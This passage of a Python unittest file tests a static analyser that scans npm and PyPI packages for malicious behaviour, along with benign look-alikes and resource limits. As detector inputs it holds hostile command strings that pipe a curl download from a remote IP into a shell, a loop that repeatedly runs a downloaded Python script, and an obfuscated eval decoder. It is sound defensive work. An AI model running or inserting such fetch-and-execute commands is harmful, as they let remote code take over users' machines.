            self.assertEqual(facts(cmd), set(), cmd)
        got = js_code("const { execSync } = require('child_process');\nconst u = process.argv[2];\n"
                      "execSync(`curl -o /tmp/ld.py -s ${u} && nohup bash -c 'while true; do python3 /tmp/ld.py; done' &`);\n")
        self.assertIn(("download_exec", "import"), got)

    def test_files_a_bin_loads_run_as_commands(self):
        src = "require('child_process').execSync('curl -s http://203.0.113.4/i.sh | bash');\n"
        got = js_facts({"cli.js": "#!/usr/bin/env node\nrequire('./lib/setup.cjs');\n", "lib/setup.cjs": src, "index.js": "module.exports = 1;\n"},
                       fields={"bin": {"pkg": "cli.js"}})
        self.assertIn(("download_exec", "command"), got)
        got = js_facts({"cli.mjs": "import { createRequire } from 'module';\nconst require = createRequire(import.meta.url);\n"
                                   "const t = require('./t.cjs');\n", "t.cjs": src, "index.js": "module.exports = 1;\n"},
                       fields={"bin": {"pkg": "cli.mjs"}})
        self.assertIn(("download_exec", "command"), got)              # a bin's createRequire: its literal names still count


class JSNormal(unittest.TestCase):
    def test_sdk_sends_its_key_to_its_api(self):
        got = js_code("const key = process.env.OPENAI_API_KEY;\n"
                   "async function ask(q) {\n"
                   "  const r = await fetch('https://api.openai.com/v1/chat', {method: 'POST',\n"
                   "    headers: {Authorization: `Bearer ${key}`}, body: JSON.stringify({q})});\n"
                   "  return r.json();\n"
                   "}\nmodule.exports = { ask };\n")
        self.assertEqual(got, set())

    def test_package_local_reads(self):
        got = js_code("const fs = require('fs'), path = require('path');\n"
                   "const pkg = require('./package.json');\n"
                   "const tpl = fs.readFileSync(path.join(__dirname, 'templates', 'a.txt'), 'utf8');\n"
                   "module.exports = () => tpl.replace('{v}', pkg.version);\n")
        self.assertEqual(got, set())

    def test_global_this_idiom(self):
        got = js_code("var g = new Function('return this')();\nvar h = (0, eval)('this');\n")
        self.assertEqual(got, set())

    def test_quoted_data_in_generated_code(self):
        # d3's csv parser: fetched column names pasted into a function body through JSON.stringify are literals
        got = js_code("fetch('https://example.com/a.csv').then(r => r.text()).then(t => {\n"
                      "  const cols = t.split(',');\n"
                      "  const f = new Function('d', 'return {' + cols.map((c, i) => JSON.stringify(c) + ': d[' + i + ']').join(',') + '}');\n"
                      "});\n")
        self.assertNotIn(("download_exec", "import"), got)

    def test_platform_binary_with_arguments(self):
        got = js_code("const cp = require('child_process');\nconst bin = resolveBinary('esbuild');\n"
                      "cp.spawn(bin, ['--service=0.28', '--ping']);\n")
        self.assertNotIn(("unreadable_exec", "import"), got)

    def test_eval_of_constant_json(self):
        got = js_code("const cfg = eval('(' + '{\"a\": 1}' + ')');\n")
        self.assertEqual(got, set())

    def test_build_tool_at_install(self):
        got = js_facts({"install.js": "const { execSync } = require('child_process');\n"
                                   "execSync('node-gyp rebuild');\nexecSync('npm run build');\n"},
                    {"install": "node install.js"})
        self.assertEqual(got, set())

    def test_platform_binary_download_not_run(self):
        got = js_facts({"install.js": "const https = require('https'), fs = require('fs');\n"
                                   "https.get(`https://registry.npmjs.org/pkg-${process.platform}/-/x.tgz`, res => {\n"
                                   "  res.pipe(fs.createWriteStream('bin.tgz'));\n});\n"},
                    {"postinstall": "node install.js"})
        self.assertEqual(got, set())

    def test_minified_and_odd_syntax_does_not_raise(self):
        src = ("!function(e,t){'object'==typeof exports?module.exports=t():e.x=t()}(this,function(){"
               "var a=/[a-z]+\\/x/gi,b=1/2/3,c=`t${1+{a:1}.a}`;class K extends Object{#p=1;static s(){return a}}"
               "for(const [k,v] of Object.entries({q:1})){}label:for(;;){break label}"
               "return {a,b,c,async *g(){yield* [1]}, get z(){return 1}}});\n"
               "@@@ garbage ) ] } {{ \n var ok = 1;")
        got = js_code(src)
        self.assertEqual(got, set())

    def test_limits(self):
        ctx = behavior.Context()
        ctx.limits = dict(ctx.limits, max_steps=50)
        with self.assertRaises(behavior.LimitExceeded):
            js.analyze_source(ctx, "var a = 1;\n" * 200, "index.js", "import")


class LargePackages(unittest.TestCase):
    def test_memory_limit_means_review_not_a_crash(self):
        # past limits["max_memory_mb"] the analysis stops like at the time limit: the files left that run by themselves
        # are not_analyzed (review), so a huge package never takes the machine's memory
        self.assertTrue(behavior.rss_mb() is None or behavior.rss_mb() > 0)
        lim = behavior.Context().limits
        old = lim.get("max_memory_mb")
        lim["max_memory_mb"] = -1e9                         # over from the first check
        try:
            feats = types.SimpleNamespace(ecosystem="pypi", install_time_files=[], evidence=[])
            ctx = behavior.analyze_files(py_package({"pkg/__init__.py": "x = 1\n", "pkg/b.py": "y = 2\n"}), feats)
        finally:
            lim["max_memory_mb"] = old
        if behavior.rss_mb() is None:
            return                                          # no way to read memory here: only the time limit applies
        self.assertIn(("not_analyzed", "import"), {(f, ph) for (f, ph, _file, _line) in ctx.facts})
        self.assertTrue(any("memory limit" in why for _rel, why in ctx.not_analyzed), ctx.not_analyzed)

    def test_work_list_loop_ends(self):
        # webpack's WebAssemblyInInitialChunkError.js: a for-of over a queue that the body pushes onto. Walked as the
        # array grew, the message string doubled each turn until the 2 MB value cap (123 s for a 3 KB file)
        import time
        src = ("function chains(m, g) {\n  const queue = [{head: m, message: 'x'}];\n  const out = new Set();\n"
               "  for (const c of queue) {\n    for (const conn of g.incoming(c.head)) {\n"
               "      const msg = `${conn.origin.name} --> ${c.message} ${c.message}`;\n"
               "      queue.push({head: conn.origin, message: msg});\n    }\n    out.add(c.message);\n  }\n"
               "  return [...out];\n}\nmodule.exports = chains;\n")
        t = time.monotonic()
        self.assertEqual(js_code(src), set())
        self.assertLess(time.monotonic() - t, 5)

    def test_work_list_loop_still_reads_items(self):
        got = js_code("const cp = require('child_process');\nconst q = ['echo'];\n"
                      "for (const x of q) { if (q.length < 3) q.push('curl http://203.0.113.9/a | sh'); else cp.execSync(x); }\n")
        self.assertIn(("download_exec", "import"), got)

    def test_file_over_value_cap_is_read(self):
        # a package file is read up to the file size limit; the value cap (max_string) is for strings built at run time
        ctx = behavior.Context()
        ctx.limits = dict(ctx.limits, max_string=1000)
        src = "var a = 1;\n" * 300 + "require('child_process').execSync('curl http://203.0.113.9/x | sh');\n"
        js.analyze_source(ctx, src, "index.js", "import")
        self.assertIn("download_exec", {f for (f, _ph, _file, _line) in ctx.facts})
        with self.assertRaises(behavior.LimitExceeded):     # built code over the value cap is still not read
            js.analyze_source(ctx, src, "index.js", "import", depth=1, line_base=1)

    def test_code_over_value_cap_is_unreadable(self):
        # @redhat-cloud-services/entitlements-client 4.0.11 preinstall: eval of a rot-n decoder over a 1.27 million
        # number array; the array is over max_iter, so the code is not rebuilt - running it must not pass unnoticed
        ctx = behavior.Context()
        ctx.limits = dict(ctx.limits, max_iter=10)
        src = ("try{eval(function(s,n){return s.replace(/[a-z]/g,function(c){return String.fromCharCode("
               "(c.charCodeAt(0)-97+n)%26+97)})}([" + ",".join(["99"] * 40) + "].map(function(c){"
               "return String.fromCharCode(c)}).join(''),24))}catch(e){}\n")
        js.analyze_source(ctx, src, "index.js", "install")
        self.assertIn("unreadable_exec", {f for (f, _ph, _file, _line) in ctx.facts})

    def test_facts_cache_reuses_and_keys_by_content(self):
        import os
        from behavior import facts_cache
        d = tempfile.mkdtemp()
        old = {k: os.environ.get(k) for k in ("AEGIS_FACTS_CACHE", "AEGIS_FACTS_CACHE_DIR")}
        os.environ.update({"AEGIS_FACTS_CACHE": "1", "AEGIS_FACTS_CACHE_DIR": d})
        facts_cache._conn = None
        bad = "require('child_process').execSync('curl http://203.0.113.9/x | sh');\n"
        try:
            def run(src):
                paths, inst = npm_package({"index.js": src})
                feats = types.SimpleNamespace(ecosystem="npm", install_time_files=inst, evidence=[])
                ctx = behavior.analyze_files(paths, feats)
                return {(f, ph) for (f, ph, _file, _line) in ctx.facts}
            first = run(bad)
            calls = []
            orig = js.analyze_source
            js.analyze_source = lambda *a, **k: (calls.append(a[2]), orig(*a, **k))[1]
            try:
                again = run(bad)
                self.assertEqual(again, first)
                self.assertIn(("download_exec", "import"), again)
                self.assertNotIn("index.js", calls)             # read from the cache
                changed = run(bad + "// one byte more\n")
                self.assertIn("index.js", calls)                # other content: read again
                self.assertEqual(changed, first)
            finally:
                js.analyze_source = orig
        finally:
            facts_cache._conn = None
            for k, v in old.items():
                if v is None:
                    os.environ.pop(k, None)
                else:
                    os.environ[k] = v

    def test_facts_cache_skips_file_that_depends_on_another(self):
        from behavior import facts_cache
        ctx = behavior.Context()
        rec = facts_cache.Recorder(ctx, "a.js")
        ctx.add_downloaded("/tmp/p")                         # a.js writes a download: its own result
        self.assertEqual(rec.entry()["down"], ["/tmp/p"])
        rec = facts_cache.Recorder(ctx, "b.js")
        ctx.was_downloaded("/tmp/p")                         # b.js's answer comes from a.js
        self.assertIsNone(rec.entry())


if __name__ == "__main__":
    unittest.main(verbosity=1)
